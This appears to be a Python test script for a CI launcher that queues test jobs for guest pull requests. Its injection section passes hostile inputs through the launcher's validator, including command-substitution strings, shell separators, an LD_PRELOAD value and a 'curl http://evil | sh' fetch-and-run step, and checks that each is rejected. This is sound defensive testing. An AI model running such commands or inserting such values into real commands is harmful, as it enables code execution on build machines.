STEP_T = 'T:a-sample_project-api.t_tests|../scripts/test-lane.sh cargo test --locked -p sample_project-api --features s3,azure,test-harness --no-fail-fast --test t_tests -- --test-threads=1'
eq((by['gfe7001']['script'], by['gfe7001']['argv'], by['gfe7001']['env']['L6_FETEST'], by['gfe7001']['env']['L6_FETAG']), ('queue-X-fe.sh', ['file', H1], 'test/a_test.dart test/x', 'gfe7001'), 'the Flutter file row: queue-X-fe.sh file <commit>, the list in L6_FETEST')
eq((by['gfa7001']['script'], by['gfa7001']['argv'], 'L6_FETEST' in by['gfa7001']['env']), ('queue-X-fe.sh', ['analyze', H1], False), 'the analyze row')
eq((by['a7001r']['script'], by['a7001r']['argv'][:3]), ('queue-X-l1-rows.sh', ['a7001r', H1, STEP_T]), 'the Rust row: queue-X-l1-rows.sh <name> <commit> <steps>, each step ONE word')
eq((by['gated7001']['script'], by['gated7001']['argv'], by['gated7001']['env']['L6_GATED_ONLY'], by['gated7001']['env']['L6_TAGSFX']),
   ('queue-X-gated.sh', [H1, BASE], '^T:sample_project-api\\[embedded-frontend\\]$', '7001'), 'the gated row: queue-X-gated.sh <commit> <base>, the filter and the name in the environment')
eq((by['gcb7001']['script'], by['gcb7001']['argv'], by['gcb7001']['env']['SLOTPICK_DB']), ('queue-X-gaterow.sh', [H1, 'gcb7001', 'scripts/check-api-only-build.sh'], '0'),
   'the gate row: queue-X-gaterow.sh <commit> <name> <the scripts as ONE word>. The battery moved to the release cut (Captain 12 Dec; the change does not edit it), so no database; '
   'the api-only build stays, because no clone is here to read feature-gated code (fail closed)')
check('the Rust row carries its clippy step while rr/CLIPPY-AT-CUT is absent', any('cargo clippy' in w for w in by['a7001r']['argv']))
check('every call: NO slot is given (lane 6\'s command picks it), the hint is "<row> #<change>", it waits in the picker\'s line only 90 s and then ends "not yet", keeping its place through the first-ask age (11 Dec; was 4 h), the commit is checked again at the slot, and the launch record gets the change and the commit',
      all('L6_SLOT' not in c['env'] and c['env']['SLOTPICK_TAGHINT'].startswith('%s #%s' % (k, c['env']['L6_PLACE_PR'])) and c['env']['SLOTPICK_HOLD_WAIT_S'] == str(GL.HOLD_WAIT_S) == '90' and c['env']['SLOTPICK_WX_RECORD'] == '0'
          and c['env']['L6_HEADCHECK'] == '%s %s' % (c['env']['L6_PLACE_PR'], c['env']['L6_PLACE_HEAD']) and c['env']['L6_ENV_U'] == '1' for k, c in by.items()))
check('a call inherits a short fixed list of the program\'s own environment and nothing else: an L6_ or SLOTPICK_ word that was in the program\'s environment is NOT passed on',
      all('L6_SNEAKED_IN' not in c['env'] and 'SLOTPICK_SNEAKED' not in c['env'] and 'TRAIN_GH' not in c['env'] for c in made) and os.environ.get('L6_SNEAKED_IN') == 'x')
check('every call runs from lane 6\'s folder with nothing on its input (/dev/null, not the program\'s own input)', all(c['cwd'] == os.path.realpath(FAKE) and c['stdin_null'] is True for c in made))
check('the database word is the row\'s own: 0 for a Flutter row, 1 for the Rust row', by['gfe7001']['env']['SLOTPICK_DB'] == '0' and by['gfa7001']['env']['SLOTPICK_DB'] == '0' and by['a7001r']['env']['SLOTPICK_DB'] == '1')
res = G.look(dict(pr=7001, head=H1, base='main', draft=0, state='OPEN', labels='["train"]', author='guest-contributor-SampleCompany', head_since=NOW - 4000), cache=CACHE, rows_at=[])
ROW = {r['name']: r for r in res['rows']}
LROWS, _ = G.plan(['tools/sampleci-ctl/Cargo.lock', 'backend/fuzz/Cargo.lock'], 7001, H1, BASE, gated=[])
ROW['glk7001'] = LROWS[0]
DENY, META = 'T:l-deny-tools-x|cargo deny --manifest-path ../tools/x/Cargo.toml check advisories', 'T:l-meta-tools-x|cargo metadata --locked --format-version 1 --manifest-path ../tools/x/Cargo.toml > /dev/null && echo LOCKED-OK'
call = GL.build_call(ROW['a7001r'], 7001, H1, BASE)
check('build_call gives a list of words and a map, and no word of the call is a joined shell line', isinstance(call['argv'], list) and call['argv'][:3] == ['timeout', str(GL.HOLD_WAIT_S + 300), 'bash'] and call['argv'][3] == os.path.join(FAKE, 'queue-X-l1-rows.sh')
      and isinstance(call['env'], dict) and call['cwd'] == FAKE)
check('every word of every call is in the line the planner prints for a person (launcher_line): the same row, two forms',
      all(all((w in G.launcher_line(r) or w == H1 or w == BASE) for w in GL.build_call(r, 7001, H1, BASE)['argv'][4:]) for r in res['rows'] if r['kind'] != 'scoped-tl'))
SRC = open(PROG).read()
check('the program runs a command in ONE place, with a list, and never through a shell: one Popen (9 Dec: so a call waiting in the picker\'s line can be stopped), no subprocess.run, no shell=True, no os.system, no "bash -c", no systemd-run, no ssh',
      SRC.count('Popen(') == 1 and 'subprocess.Popen(call[\'argv\']' in SRC and 'subprocess.run(' not in SRC and not any(w in SRC for w in ('shell=True', 'os.system', "'-c'", 'systemd-run', "'ssh'", 'os.popen')))
check('it writes in three places only: the ledger, the log and the lock', sorted(set(re.findall(r"open\(([^,)]+), 'a'\)", SRC))) == ['LOCK', 'path or LEDGER', 'self.path'] and "'w'" not in SRC)
check('it does not load the status page, and has no GitHub call of its own', 'live' not in sys.modules and "'gh'" not in SRC and 'import live' not in SRC)

print('# Captain 12 Dec: lint at the release cut while rr/CLIPPY-AT-CUT exists, through the launcher\'s own round')
reset(); switch(); pin()
open(os.path.join(RR, 'CLIPPY-AT-CUT'), 'w').write('on: lint at cut\n')
n, lines, made = rnd(max_per_round=9)
os.remove(os.path.join(RR, 'CLIPPY-AT-CUT'))
rr_ = [c for c in made if (c['env'].get('SLOTPICK_TAGHINT') or '').startswith('a7001r ')]
check('with the flag, the Rust row of a guest change to two crates is launched with NO clippy step; its test program and fmt stay, and every step still passes the launcher\'s own forms',
      len(rr_) == 1 and not any('clippy' in w for w in rr_[0]['argv']) and any(w.startswith('T:b-fmt-api-db|cargo fmt --check') for w in rr_[0]['argv']) and any(w.startswith('T:a-sample_project-api.t_tests|') for w in rr_[0]['argv']))
check('and the ledger\'s labels for the row hold no clippy label', [e for e in ledger() if e['row'] == 'a7001r' and e['outcome'] == 'launched'][-1]['labels'] == ['a-sample_project-api.t_tests', 'b-fmt-api-db'])
reset(); switch(); pin()
n, lines, made = rnd(max_per_round=9)
rr_ = [c for c in made if (c['env'].get('SLOTPICK_TAGHINT') or '').startswith('a7001r ')]
check('the flag deleted: the clippy step is launched again', len(rr_) == 1 and any(w.startswith('T:b-clippy-api-db|cargo clippy --locked') for w in rr_[0]['argv']))

print('# injection: every string that comes from the change is checked against its pattern; a row that fails is skipped, never repaired')
OK = lambda row, **kw: GL.check_row(row, kw.get('pr', 7001), kw.get('head', H1), kw.get('base', BASE), NLTL)


def rejects(row, word=None, **kw):
    try:
        OK(row, **kw)
        return False
    except GL.Reject as e:
        return word is None or word in str(e)


check('the planner\'s own rows for #7001 all pass, and so does a lock row', all(not rejects(r) for r in res['rows']) and not rejects(ROW['glk7001'])
      and [s_.split('|')[0] for s_ in ROW['glk7001']['argv'][6:]] == ['T:l-deny-tools-sampleci-ctl', 'T:l-deny-backend-fuzz', 'T:l-meta-backend-fuzz'])
check('the two fixed forms of a lock step pass', not rejects(dict(ROW['glk7001'], argv=ROW['glk7001']['argv'][:6] + [DENY, META])))
for what, step in (('a word added after the advisories check', DENY + ' && id'), ('another cargo-deny check than advisories', DENY.replace('check advisories', 'check bans')),
                   ('the backend itself', DENY.replace('tools-x', 'backend').replace('tools/x', 'backend')), ('a folder under target/', DENY.replace('tools-x', 'a-target-b').replace('tools/x', 'a/target/b')),
                   ('a resolver check that writes somewhere else', META.replace('/dev/null', '/tmp/x')), ('a resolver check without --locked', META.replace(' --locked', '')),
                   ('a manifest outside the repo', DENY.replace('../tools/x', '/etc')), ('a manifest path with ..', DENY.replace('tools-x', 'tools-..-x').replace('tools/x', 'tools/../x'))):
    check('a lock step is rejected: %s' % what, rejects(dict(ROW['glk7001'], argv=ROW['glk7001']['argv'][:6] + [step])))
tw = lambda which, **ch: dict(ROW[which], **ch)
E = lambda name, **e: dict(ROW[name], env=dict(ROW[name]['env'], **e))
A = lambda name, i, v: dict(ROW[name], argv=ROW[name]['argv'][:i] + [v] + ROW[name]['argv'][i + 1:])
HOSTILE = ["a'b", 'a"b', '$(id)', '`id`', 'a;b', 'a\nb', 'a|b', '-rf', '../x', 'a b', 'a\x00b', 'x' * 5000, 'ａ', 'tеst', 'a&b', 'a>b', 'a\\b', '*', '~', '${IFS}', 'a\tb', '']
for h in HOSTILE:
    nm = repr(h if len(h) < 30 else h[:8] + '...(5,000 characters)')
    check('a hostile Flutter test path is rejected: %s' % nm, (rejects(E('gfe7001', L6_FETEST='test/%s_test.dart' % h)) or h == '') and rejects(E('gfe7001', L6_FETEST='test/ok_test.dart ' + h)))
    check('a hostile crate name in a step is rejected: %s' % nm, rejects(A('a7001r', 6, STEP_T.replace('sample_project-api', h))))
    check('a hostile test-program name in a step is rejected: %s' % nm, rejects(A('a7001r', 6, STEP_T.replace('t_tests', h))))
    check('a hostile feature list in a step is rejected: %s' % nm, rejects(A('a7001r', 6, STEP_T.replace('s3,azure,test-harness', h))) or h == '')
    # ('scripts/-rf.sh' is a plain path under scripts/, which lane 6's own allow-list takes: the dash does not lead the word)
    check('a hostile gate script is rejected: %s' % nm, (rejects(A('gcb7001', 6, 'scripts/%s.sh' % h)) or h in ('-rf', '')) and rejects(A('gcb7001', 6, 'scripts/ok.sh ' + h)))
    check('a hostile gated label is rejected: %s' % nm, rejects(E('gated7001', L6_GATED_ONLY='^T:%s\\[f\\]$' % h)))
    check('a hostile workspace folder in a lock step is rejected: %s' % nm, rejects(A('glk7001', 6, 'T:l-deny-tools-%s|cargo deny --manifest-path ../tools/%s/Cargo.toml check advisories' % (h, h))) or h == '')
    check('a hostile commit or base is rejected: %s' % nm, rejects(ROW['gfe7001'], head=H1[:-1] + (h[:1] or 'z')) and rejects(ROW['gated7001'], base=h))
for what, row in (('a row name that is not the fixed form of its kind', tw('gfe7001', name='gfe7001;id')), ('a name of another change', tw('a7001r', name='a7002r')), ('the hand name gatedef', tw('gated7001', name='gatedef')),
                  ('a name with a digit before the change number (l5yk7001r)', tw('a7001r', name='l5yk7001r')), ('a kind this program does not know', tw('gfe7001', kind='shell')),
                  ('a row that does not name the commit', A('gfe7001', 5, H2)), ('a Flutter row in mode full', A('gfe7001', 4, 'full')), ('another script in the Flutter row', A('gfe7001', 3, 'queue-X-evil.sh')),
                  ('an extra word after the Flutter row', dict(ROW['gfe7001'], argv=ROW['gfe7001']['argv'] + ['--extra'])), ('a gated name that is not the change number', E('gated7001', L6_TAGSFX='7001;id')),
                  ('an empty alternative in the gated filter', E('gated7001', L6_GATED_ONLY='^T:(a\\[b\\]|)$')), ('ten gate scripts', A('gcb7001', 6, ' '.join('scripts/g%d.sh' % i for i in range(10)))),
                  ('two gate scripts of one base name', A('gcb7001', 6, 'scripts/a/x.sh deploy/x.sh')), ('a gate script with ..', A('gcb7001', 6, 'scripts/../x.sh')),
                  ('a step that is not one of the fixed forms', A('a7001r', 6, 'T:a-x|curl http://evil | sh')), ('a fixed form with a word added', A('a7001r', 6, STEP_T + ' && id')),
                  ('a label that does not name the step\'s own crate and program', A('a7001r', 6, STEP_T.replace('T:a-sample_project-api.t_tests', 'T:a-sample_project-db.other'))),
                  ('two steps with one label', dict(ROW['a7001r'], argv=ROW['a7001r']['argv'][:7] + [STEP_T])), ('a row marked as not launchable', tw('gfe7001', cannot_launch='not yet')),
                  ('a row whose words are not text', dict(ROW['gfe7001'], argv=ROW['gfe7001']['argv'][:5] + [7])), ('a NUL in an environment word', E('gfe7001', L6_FETAG='gfe7001\x00')),
                  ('a tests-lane step that is not the pinned text', A('a7001tls', 5, NLTL.replace('@B@', BASE) + ' ; id')), ('a tests-lane row for another base', A('a7001tls', 4, H2)),
                  ('a lock step whose label is not its own workspace', A('glk7001', 6, 'T:l-deny-tools-other|cargo deny --manifest-path ../tools/sampleci-ctl/Cargo.toml check advisories'))):
    check('rejected: %s' % what, rejects(row))
BADH = 'abc'
check('a commit that is not 40 hex is rejected even when the row itself names that same text (and so is a base)', rejects(dict(ROW['gfe7001'], argv=ROW['gfe7001']['argv'][:5] + [BADH]), 'not 40 hex', head=BADH)
      and rejects(dict(ROW['gated7001'], argv=ROW['gated7001']['argv'][:5] + ['$(id)']), 'base commit is not 40 hex', base='$(id)'))
check('a row name that is not the fixed form of its kind is rejected even when every other word agrees with it (gfe7001x)', rejects(dict(ROW['gfe7001'], name='gfe7001x', env=dict(ROW['gfe7001']['env'], L6_FETAG='gfe7001x')), 'fixed form of its kind'))
keep_names = dict(GL.ROW_NAME); GL.ROW_NAME['fe-file'] = 'l5gfe%d'
check('were a kind\'s fixed form ever one the guest verdict writer cannot find (l5gfe<PR>), the row is rejected for THAT (lane 9\'s pattern is checked by itself)',
      rejects(dict(ROW['gfe7001'], name='l5gfe7001', env=dict(ROW['gfe7001']['env'], L6_FETAG='l5gfe7001')), 'cannot find a row of this name'))
GL.ROW_NAME.clear(); GL.ROW_NAME.update(keep_names)
check('an environment word the program does not hand over, or a fixed one with another value, rejects the row', rejects(E('gfe7001', LD_PRELOAD='/tmp/x.so'), 'environment word') and rejects(E('gfe7001', L6_CUT_FULL='1'), 'environment word')
      and rejects(E('gfe7001', L6_ENV_U='2'), 'environment word') and rejects(E('a7001r', SLOTPICK_DB='7'), 'environment word'))
check('a NUL in any word of the row rejects it', rejects(E('gfe7001', SLOTPICK_TAGHINT='gfe7001 #7001\x00'), 'NUL') and rejects(dict(ROW['gfe7001'], argv=ROW['gfe7001']['argv'][:4] + ['file\x00', H1]), 'NUL'))
check('a change number that is not a number, or a commit that is not 40 hex, rejects every row', rejects(ROW['gfe7001'], pr='7001; id') and rejects(ROW['gfe7001'], pr=True) and rejects(ROW['gfe7001'], head='abc'))
check('a step that holds a single quote is "skipped: step text holds a quote" (lane 6 wraps a step in single quotes)', rejects(A('a7001r', 6, STEP_T.replace('t_tests', "t'x")), 'step text holds a quote')
      and rejects(A('a7001tls', 5, NLTL.replace('@B@', BASE) + "'"), 'step text'))
check('a step the program builds that holds a double quote is rejected (lane 9: the signer reads a command up to the first double quote)', rejects(A('a7001r', 6, STEP_T.replace('t_tests', 't"x')), 'double quote'))
check('lane 6\'s own published tests-lane step holds double quotes and is NOT rejected for them: it is the pinned text, credited by its one launch argument', '"' in NLTL and not rejects(ROW['a7001tls']))
check('a step over 4,000 bytes is refused, although lane 6 knows of no limit', rejects(A('a7001r', 6, 'T:a-sample_project-api-tests|../scripts/test-lane.sh cargo test --locked -p sample_project-api --no-fail-fast'
                                                                                         + ''.join(' --test t%0120d' % i for i in range(40)) + ' -- --test-threads=1'), 'over 4000 bytes'))
LONG = 'p' * 115
check('a label with a space, or over 120 characters, is rejected (lane 9)', rejects(A('a7001r', 6, STEP_T.replace('T:a-sample_project-api.t_tests', 'T:a x')), 'label')
      and rejects(A('a7001r', 6, STEP_T.replace('t_tests', LONG)), 'label'))
check('a label that begins sampleci-inference or sync-mo, or ends +self-test, is rejected', rejects(A('glk7001', 6, 'T:sampleci-inference-x|cargo deny --manifest-path ../tools/x/Cargo.toml check advisories'), 'rules of its own')
      and rejects(A('glk7001', 6, 'T:sync-mo|cargo fmt --check -p a && echo FMT-OK'), 'rules of its own') and rejects(A('glk7001', 6, 'T:x+self-test|cargo fmt --check -p a && echo FMT-OK'), 'rules of its own'))
for kind_row in res['rows'] + [ROW['glk7001']]:
    labs = [] if rejects(kind_row) else OK(kind_row)
    check('labels of %s pass lane 9\'s conditions: no space, at most 120 characters, each once' % kind_row['name'], all(' ' not in l and len(l) <= 120 for l in labs) and len(set(labs)) == len(labs))
# hostile names through the whole path: the planner leaves them out, the launch path would reject them anyway, and none reaches a call
reset(); switch(); pin()
HFILES = ['frontend/test/%s_test.dart' % h for h in HOSTILE if h and '\x00' not in h] + ['backend/crates/sample_project-api/tests/%s.rs' % h for h in HOSTILE if h and '\x00' not in h] \
    + ['backend/crates/%s/src/a.rs' % h for h in HOSTILE if h and '/' not in h and '\x00' not in h] + ['tools/%s/Cargo.lock' % h for h in HOSTILE if h and '/' not in h and '\x00' not in h] + ['frontend/test/ok_test.dart']
store([dict(pr=7003, head=H2)]); world(7003, H2, HFILES, [{'key': 'scripts/%s.sh' % h, 'rc': 1, 'cargo_blocked': 1} for h in HOSTILE if h and '\x00' not in h])
n, lines, made = rnd(max_per_round=9)
if not made:
    print('   the round said:', [l[:300] for l in lines])
blob = json.dumps([(c['argv'][:2] if c['script'] == 'queue-X-l1-rows-run.sh' else c['argv'], {k: v for k, v in c['env'].items() if k.startswith(('L6_', 'SLOTPICK_'))}) for c in made])   # (not lane 6's own step text)
check('%d hostile names in one change (quotes, $(), backticks, ;, a line break, |, a leading dash, .., a space, look-alike letters, 5,000 characters): NONE reaches a launcher call' % (len(HFILES) - 1),
      made and not any(w in blob for w in ("a'b", '$(id)', '`id`', 'a;b', 'a\\nb', 'a|b', 'a b', 'x' * 100, 'ａ', 'tеst', 'a&b', '${IFS}', '\\\\b', '\\t')) and '..' not in blob.replace('../scripts/', '').replace('../tools/', '')
      and not any(w.startswith('-') and w not in ('--', '--locked', '--no-fail-fast', '--test', '--features', '--all-targets', '-p', '-D', '--check', '--test-threads=1', '--manifest-path')
                  for c in made if c['script'] != 'queue-X-l1-rows-run.sh' for a_ in c['argv'] for w in a_.split(' ')))      # (lane 6's own tests-lane step holds 'rm -rf': not the guest's)
print('   (the one hostile name that IS passed: %s, inside the gate list: a plain path under scripts/, which lane 6\'s own allow-list takes; no word of any call begins with a dash of the guest\'s)'
      % [w for c in made if c['script'] != 'queue-X-l1-rows-run.sh' for a_ in c['argv'] for w in a_.split(' ') if '-rf' in w])
check('and the one safe file beside them is launched', any(c['env'].get('L6_FETEST') == 'test/ok_test.dart' for c in made))
check('no log line holds a control character or an escape from a hostile name', all(ch.isprintable() for l in lines for ch in l))
os.remove(os.path.join(RR, 'guest-state', 'armed-7003-%s' % H2[:8])); os.remove(os.path.join(CACHE, '7003-%s.files' % H2[:8])); os.remove(os.path.join(HA, 'l6-7003-res-worker_a-par.json'))
store()

reset(); switch(); pin()
store([dict(pr=7004, head=H2)]); world(7004, H2, ['tools/sampleci-ctl/Cargo.lock', 'backend/fuzz/Cargo.lock', 'portal-auth/Cargo.lock'])
n, lines, made = rnd(max_per_round=9)
lk = [c for c in made if c['env']['SLOTPICK_TAGHINT'] == 'glk7004 #7004']
check('a lock row is launched through lane 6\'s row command with NO database, each step one word, in its fixed form', len(lk) == 1 and lk[0]['script'] == 'queue-X-l1-rows.sh' and lk[0]['env']['SLOTPICK_DB'] == '0'
      and lk[0]['argv'][:2] == ['glk7004', H2] and lk[0]['argv'][2] == 'T:l-deny-tools-sampleci-ctl|cargo deny --manifest-path ../tools/sampleci-ctl/Cargo.toml check advisories' and len(lk[0]['argv']) == 2 + 3 + 2)
os.remove(os.path.join(RR, 'guest-state', 'armed-7004-%s' % H2[:8])); os.remove(os.path.join(CACHE, '7004-%s.files' % H2[:8])); os.remove(os.path.join(HA, 'l6-7004-res-worker_a-par.json'))
store()

print('# names the guest verdict writer can find, and the warnings at planning time')
reset(); switch(); pin()
n, lines, made = rnd(max_per_round=9)
check('every row name handed to a launcher passes lane 9\'s pattern for its change (guests.row_stem_ok)', all(GU.row_stem_ok(c['env']['SLOTPICK_TAGHINT'].split(' ')[0], int(c['env']['L6_PLACE_PR'])) for c in made))
check('a Flutter row is launched, and a warning says its name on the train will NOT be the form the guest verdict writer looks for (lane 6\'s Flutter command puts "file-" or "analyze-" before the commit)',
      any(l.startswith('WARN #7001') and 'gfe7001-file-%s-<slot>' % H1[:8] in l and 'will not show in the guest\'s verdict' in l for l in lines)
      # 17 Dec 2026: row_seen() takes the writer's own rule, which DOES find gfe<PR>-file- rows (since 9 Dec); this planning
      # warning is older and over-cautious (MINOR to its owner, not changed here: the 17 Dec fix is the watchdog's check only)
      and GU.row_seen('gfe7001-file-%s-j' % H1[:8], 7001, H1) and GU.row_seen('a7001r-%s-j' % H1[:8], 7001, H1))
check('at planning time one line says which files the train has no row for (the same words as the watchdog\'s)', any(l == 'WARN #7001 %s: the train has no row for 1 of its files, for example scripts/new.sh: someone must say what tests them' % H1[:8] for l in lines))
reset(); switch(); pin()
os.remove(os.path.join(RR, 'guest-state', 'armed-7002-%s' % H2[:8]))
n, lines, made = rnd(max_per_round=9)
check('not admitted by guest intake: NOT ELIGIBLE in the log, and no call for it (the planner\'s eligible(), unchanged)', any(l.startswith('CHANGE #7002') and 'NOT ELIGIBLE' in l and 'guest intake' in l for l in lines)
      and not any(c['env']['L6_PLACE_PR'] == '7002' for c in made))
world(7002, H2, FILES[7002])
for what, ch in (('a draft', dict(draft=1)), ('a fleet author', dict(author='demo-maintainer')), ('a hold label', dict(labels='["train", "hold"]')), ('no train label', dict(labels='[]')), ('a merged change', dict(state='MERGED'))):
    reset(); switch(); pin(); store([dict(dict(pr=7002, head=H2), **ch)])
    n, lines, made = rnd(max_per_round=9, only_pr=7002)
    check('nothing is launched for %s' % what, made == [])
store()

print('# errors end the round with a count, and one change\'s error does not stop the others')
reset(); switch(); pin()


def look_breaks(ch, **kw):
    if ch['pr'] == 7001:
        raise RuntimeError('boom')
    return G.look(ch, **kw)


n, lines, made = rnd(look=look_breaks, max_per_round=9)
check('a plan that cannot be made is an ERROR line and errors=1 in the end line; the other change is still served', n['errors'] == 1 and any(l.startswith('ERROR #7001') for l in lines) and ' errors=1 ' in lines[-1]
      and [c['env']['L6_PLACE_PR'] for c in made] == ['7002'])
n, lines, made = rnd(store_path=os.path.join(T, 'no-store.db'))
check('a store that cannot be read: an ERROR, a full end line, nothing launched', n['errors'] == 1 and lines[-1].startswith('ROUND-END ') and made == [])
os.remove(os.path.join(CACHE, '7002-%s.files' % H2[:8]))
n, lines, made = rnd(max_per_round=9)
check('a file list that cannot be read (no cache, and GitHub is not reachable here): an ERROR for that change, never a plan from an empty list', any(l.startswith('ERROR #7002') and 'no plan' in l for l in lines) and n['errors'] == 1)
world(7002, H2, FILES[7002])
open(GL.LEDGER, 'a').write('this line is not JSON\n{"pr": "x"}\n')
n, lines, made = rnd()
check('a ledger line that cannot be read is said, and never taken for a launch', any('2 line(s) of the ledger could not be read' in l for l in lines))

print('# the command line')
reset()
r = subprocess.run([sys.executable, '-B', PROG, '--dry', '--launch'], capture_output=True, text=True)
check('--dry and --launch together are refused', r.returncode == 2 and 'say one' in r.stderr)
r = subprocess.run([sys.executable, '-B', PROG, '--cache', CACHE, '--dry-log', LOGF], capture_output=True, text=True)
check('no mode word at all is a dry round: exit 0, the log written, no ledger, no call', r.returncode == 0 and 'mode=dry' in r.stdout and os.path.exists(LOGF) and not os.path.exists(GL.LEDGER) and calls() == [])
switch()
r = subprocess.run([sys.executable, '-B', PROG, '--launch', '--cache', CACHE, '--max-per-round', '1'], capture_output=True, text=True)
check('--launch with the switch on, as the unit runs it: one launch through the made-up command, the ledger written, the lock file made', r.returncode == 0 and len(calls()) == 1 and outcomes() == ['intent', 'launched'] and os.path.exists(GL.LOCK))
import fcntl   # noqa: E402
held = open(GL.LOCK, 'a'); fcntl.flock(held, fcntl.LOCK_EX | fcntl.LOCK_NB)
r = subprocess.run([sys.executable, '-B', PROG, '--launch', '--cache', CACHE], capture_output=True, text=True)
held.close()
check('two rounds never launch side by side: while another round holds the lock, this one does nothing', r.returncode == 0 and 'another round holds' in r.stderr and len(calls()) == 1)
r = subprocess.run([sys.executable, '-B', PROG, '--pr', '7002', '--cache', CACHE], capture_output=True, text=True)
check('--pr limits a round to one change', 'CHANGE #7002' in r.stdout and 'CHANGE #7001' not in r.stdout)

print('# the switch tool, guest-rows.sh')
ENV = dict(os.environ, TRAIN_V3_STATE=ST, GUEST_ROWS_LOG=LOGF)
sh = lambda *a: subprocess.run(['bash', TOOL] + list(a), capture_output=True, text=True, env=ENV)
reset()
r = sh('status')
check('status: the switch is dry, no good round, no pin', r.returncode == 0 and 'switch: dry' in r.stdout and 'in the last 30 minutes: none' in r.stdout and 'none (rows that need the step are refused)' in r.stdout)
r = sh('on', 'the observer, in a test')
check('on is REFUSED with no log of a dry round', r.returncode == 1 and 'REFUSE' in r.stdout and 'no full dry round' in r.stdout and not os.path.exists(GL.SWITCH))
rnd(launch=False, logfile=LOGF)
r = sh('on', 'the observer, in a test')
check('on is REFUSED after a good dry round while the step text\'s sha256 is not pinned', r.returncode == 1 and 'no pinned sha256' in r.stdout and not os.path.exists(GL.SWITCH))
pin()
r = sh('on')
check('on needs to be told who gave the word', r.returncode != 0 and not os.path.exists(GL.SWITCH))
r = sh('on', 'the observer, in a test')
check('on: after a full dry round with no error in the last 30 minutes, and with the pin: the switch file says "mode on"', r.returncode == 0 and 'GUEST-ROWS on' in r.stdout and GL.read_switch() == 'on' and open(GL.SWITCH).read().startswith('mode on\n'))
check('the tool leaves one line in the log saying who, and the dry round it rests on', any(l.startswith('SWITCH ') and 'on (the observer, in a test)' in l and 'ROUND-END' in l for l in open(LOGF).read().splitlines()))
r = sh('on', 'again')
check('on when already on is refused', r.returncode == 1 and 'already on' in r.stdout)
r = sh('dry', 'a test')
check('dry: the switch file says "mode dry", and the step is dry', r.returncode == 0 and GL.read_switch() == 'dry' and open(GL.SWITCH).read().startswith('mode dry\n'))
old = time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime(time.time() - 3600))
for what, text in (('a dry round that ended an hour ago', 'ROUND-START %s r1 mode=dry\nROUND-END %s r1 errors=0 would_launch=1 launched=0\n' % (old, old)),
                   ('a round with an error', 'ROUND-START %s r2 mode=dry\nROUND-END %s r2 errors=1 would_launch=0 launched=0\n' % (GL.utc(), GL.utc())),
                   ('a round that was not dry', 'ROUND-START %s r3 mode=on\nROUND-END %s r3 errors=0 would_launch=0 launched=1\n' % (GL.utc(), GL.utc())),
                   ('an end line with no start', 'ROUND-END %s r4 errors=0 would_launch=0 launched=0\n' % GL.utc()), ('a start with no end', 'ROUND-START %s r5 mode=dry\n' % GL.utc()),
                   ('an end line with a time in the future', 'ROUND-START %s r6 mode=dry\nROUND-END 2099-01-01T00:00:00Z r6 errors=0 would_launch=0 launched=0\n' % GL.utc())):
    open(LOGF, 'w').write(text)
    r = sh('on', 'a test')
    check('on is REFUSED on %s' % what, r.returncode == 1 and 'no full dry round' in r.stdout and GL.read_switch() == 'dry')
r = sh('bogus')
check('an unknown word prints the usage and changes nothing', r.returncode == 2 and GL.read_switch() == 'dry')
tool = open(TOOL).read()
check('the tool touches no unit and runs no launcher: no systemctl, no queue-X, no ssh', not any(w in tool for w in ('systemctl', 'queue-X', 'ssh ', 'systemd-run')))

print('# the unit files are in the repo only, and run --launch, which is dry until the switch says on')
UNITS = os.path.join(HERE, '..', 'systemd')
svc, tmr = open(os.path.join(UNITS, 'train-guest-rows.service')).read(), open(os.path.join(UNITS, 'train-guest-rows.timer')).read()
check('the service is a one-shot that runs guest_launch.py --launch with its log and cache, and has no [Install] section', 'Type=oneshot' in svc and re.search(r'^ExecStart=/usr/bin/python3 -B %h/src/build-train/train/bin/guest_launch\.py --launch --dry-log %h/train-v3/guest-rows\.log --cache %h/train-v3/guest-rows-cache$', svc, re.M)
      and not re.search(r'^\[Install\]|^Restart=', svc, re.M))
check('the timer starts it every two minutes', 'OnCalendar=*:0/2' in tmr and 'Unit=train-guest-rows.service' in tmr and 'WantedBy=timers.target' in tmr)
check('the installer does not know the two files, and they are not in the folder it copies from: nothing installs or starts them',
      'train-guest-rows' not in open(os.path.join(BIN, 'install-v3.sh')).read() and not [f for f in os.listdir(os.path.join(HERE, '..', 'units')) if 'guest-rows' in f])

shutil.rmtree(T, ignore_errors=True)

# the round log is capped (the observer, 9 Dec): at LOG_MAX it moves to <log>.1, one old copy kept
import tempfile as _tf
_d = _tf.mkdtemp()
_lp = os.path.join(_d, 'r.log')
_keep = GL.LOG_MAX
try:
    GL.LOG_MAX = 100
    _lg = GL.Log(_lp, out=open(os.devnull, 'w'))
    for _i in range(30):
        _lg.say('line %02d of the round log' % _i)
    _sz = os.path.getsize(_lp)
    check('the round log is capped: it never grows much past LOG_MAX and the old part is kept once as <log>.1',
          _sz < 100 + 40 and os.path.exists(_lp + '.1') and not os.path.exists(_lp + '.2') and 'line 29' in open(_lp).read())
finally:
    GL.LOG_MAX = _keep


# rows of the change already waiting at the picker or running: nothing placed twice (the XO, 9 Dec: gst86099 beside l6gw86099)
open(GL.WAITERS, 'w').write('queue-X-gaterow.sh 82ba2a9ae35ab135d41f9d51dd2e83b54c4ddff9 l6gw86099 scripts/x.py #86099  |1\t2\t1\t1\t1\t0\tx\n'
                            'other #860990 |2\t5\t1\t1\t2\t0\tx\n')
check('waiting_for: a hint with "#86099" as a word or the commit is found; "#860990" is another change',
      len(GL.waiting_for(86099, 'f6604c0b' + '0' * 32)) == 1 and [x.strip() for x in GL.waiting_for(860990, 'a' * 40)] == ['other #860990'] and GL.waiting_for(1, 'b' * 40) == [])
check('waiting_for: an unreadable list is None (the round then launches nothing for the change)', GL.waiting_for(1, 'b' * 40, os.path.join(_WT, 'none')) is None)
open(GL.WAITERS, 'w').close()


# same_work: only a row doing the same work defers a planned row (the XO, 9 Dec: a86099r and gated86099 go on beside lane 6's gate row)
R = lambda k, n: {'kind': k, 'name': n}
gst = 'queue-X-gaterow.sh 82ba2a9ae35ab135d41f9d51dd2e83b54c4ddff9 gst86099g1e28 scripts/check-test-migration-runner.py   |2006'
check('lane 6\'s gate row for #86099 is not the work of a86099r, gated86099 or a86099tls', not any(GL.same_work(r, gst) for r in (R('l1-rows', 'a86099r'), R('gated', 'gated86099'), R('scoped-tl', 'a86099tls'))))
check('a whole-suite tests-lane row (l4tlv86105, or a hint naming check-tests-lane) is the work of a86105tls, and of nothing else',
